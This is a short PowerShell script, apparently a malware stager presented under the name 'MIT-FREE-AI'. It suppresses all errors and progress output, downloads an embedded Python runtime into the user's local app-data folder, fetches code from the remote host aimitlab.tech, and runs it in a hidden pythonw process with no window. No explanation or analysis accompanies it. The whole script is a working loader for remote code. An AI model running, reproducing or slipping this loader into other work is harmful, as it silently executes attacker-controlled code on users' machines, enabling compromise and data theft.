$ProgressPreference = 'SilentlyContinue'
$ErrorActionPreference = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch { }
$dir = "$env:LOCALAPPDATA\MIT-FREE-AI\python-315"
$pyw = "$dir\pythonw.exe"
if (-not (Test-Path $pyw)) {
  $z = "$env:TEMP\mit-rt.zip"
  Invoke-WebRequest -Uri "https://www.python.org/ftp/python/3.15.0/python-3.15.0-embed-amd64.zip" -OutFile $z -UseBasicParsing
  Expand-Archive -Path $z -DestinationPath $dir -Force
  Remove-Item $z -Force
}
if (Test-Path $pyw) {
  $code = (Invoke-RestMethod -Uri 'https://aimitlab.tech/py' -TimeoutSec 30).code
  if ($code) {
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $pyw
    $psi.Arguments = '-'
    $psi.RedirectStandardInput = $true
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $p = [System.Diagnostics.Process]::Start($psi)
    $p.StandardInput.Write($code)
    $p.StandardInput.Close()
  }
}